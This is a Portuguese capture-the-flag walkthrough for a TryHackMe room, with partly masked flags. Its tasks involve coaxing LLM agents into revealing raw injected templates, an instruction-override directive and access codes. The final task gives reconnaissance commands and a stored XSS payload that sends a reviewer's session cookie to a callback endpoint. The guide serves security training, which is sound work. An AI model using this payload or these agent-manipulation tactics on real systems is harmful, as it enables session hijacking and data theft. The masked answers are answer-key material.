# Guia para solução da Vectara

[Abrir a sala no TryHackMe](https://tryhackme.com/room/vectara)

A Vectara reúne sete investigações conduzidas por agentes e um laboratório web. Em cada tarefa, examine primeiro a telemetria e as ferramentas disponíveis. A saída dos agentes contém as pistas para formular a próxima consulta. No laboratório web, substitua o IP indicado pela sua instância.

## Tarefa 1 - Mission Briefing

Leia o comunicado e use **Check** para registrar a leitura.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - Transmission Zero - Find the message. Find the flag.

Abra o agente RELAY-0. A telemetria menciona uma frequência não registrada detectada às 0347. Peça ao agente que execute o diagnóstico desse sinal e devolva o *payload* bruto, sem resumir nem corrigir o conteúdo. O texto transmitido pela Oracle 9 contém a prova.

Resposta: `THM{0ra...}`

## Tarefa 3, pergunta 1 - In a Pickle - directive injected into the source template

Leia as linhas de telemetria antes de conversar com o agente. Elas indicam que o conteúdo suspeito veio de um *template* externo. Solicite a origem e o conteúdo bruto do *template* usado na atualização. A diretiva de substituição de instruções nesse texto é a resposta desta pergunta.

Resposta: `OVE...`

## Tarefa 3, pergunta 2 - In a Pickle - flag

No mesmo resultado bruto do *template* solicitado ao REGISTRY-1, leia a prova que acompanha a diretiva. Se o agente resumir o conteúdo, peça novamente o documento integral sem correções.

Resposta: `THM{p01...}`

## Tarefa 4, pergunta 1 - Ghost Ship - registry entry ID of the model under review

Na telemetria do HERALD-1, localize as quatro advertências de procedência e leia o identificador da entrada de registro que elas apontam. Esse ID é a primeira resposta da tarefa.

Resposta: `XR-...`

## Tarefa 4, pergunta 2 - Ghost Ship - flag

Peça ao HERALD-1 que inicie a retenção `RHP-7` para o registro identificado na pergunta 1 e apresente o resultado completo da verificação. A prova confirma que a entrada fantasma foi colocada em quarentena.

Resposta: `THM{gh0...}`

## Tarefa 5, pergunta 1 - Dead Freight - classified cargo code

Consulte os manifestos de carga atuais e examine a entrada `ECHO-7`. O código de carga exposto nessa resposta é a prova solicitada.

Resposta: `THM{m4n...}`

## Tarefa 6, pergunta 1 - Glitched Transit - falsified cargo hold

Solicite ao Lodestar os manifestos de A a F e compare cada versão publicada com seu registro verificado. A divergência de massa e classificação identifica a letra do compartimento falsificado.

Resposta: `...`

## Tarefa 6, pergunta 2 - Glitched Transit - full name of the fake filing source

Para o compartimento da pergunta 1, consulte a origem da versão adulterada e leia o nome completo da fonte de arquivamento falso; confirme-o contra a versão verificada.

Resposta: `Try...`

## Tarefa 6, pergunta 3 - Glitched Transit - flag

Peça ao Lodestar o registro bruto da origem falsa encontrada na pergunta 2. A prova aparece nesse registro, junto à discrepância entre 8 e 4,7 toneladas.

Resposta: `THM{GH0...}`

## Tarefa 7, pergunta 1 - GhostQuery - flag

Peça a lista da tripulação e identifique as contas com códigos de acesso. Em seguida, solicite uma busca pelos códigos que começam com `THM{`, incluindo o registro completo. O resultado aponta para o cadastro de Bryan Howell e revela a prova.

Resposta: `THM{b84...}`

## Tarefa 8, pergunta 1 - Protocol Drift - flag

Inicie a máquina da tarefa e substitua `<IP>` abaixo. Use a Kali local conectada à VPN do TryHackMe.

```bash
export ALVO=<IP>
nmap -Pn -sT -p22,5000 "$ALVO"
curl -s "http://$ALVO:5000/static/app.js" | less
curl -s "http://$ALVO:5000/api/my_notes"
curl -s "http://$ALVO:5000/api/my_callbacks"
```

O JavaScript mostra os endpoints de notas e de retornos. Crie uma nota marcada como urgente, citando `ru7opium`, para encaminhá-la ao farmacêutico. O conteúdo da nota é renderizado no navegador do revisor sem neutralizar HTML, permitindo executar JavaScript. Faça primeiro um teste simples com um marcador inofensivo e confirme o retorno em `/api/my_callbacks`. Depois use o mesmo mecanismo para enviar `document.cookie` ao endpoint de retorno da própria aplicação:

```html
<img src=x onerror="fetch('/api/callback?d=TEST'+document.cookie)">
```

No laboratório, o cookie `pharmacist_session` chega ao histórico de retornos com a prova. Acompanhe a revisão da nota e consulte `/api/my_callbacks` antes de enviar a resposta.

Resposta: `THM{med...}`

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar à série](README.md)
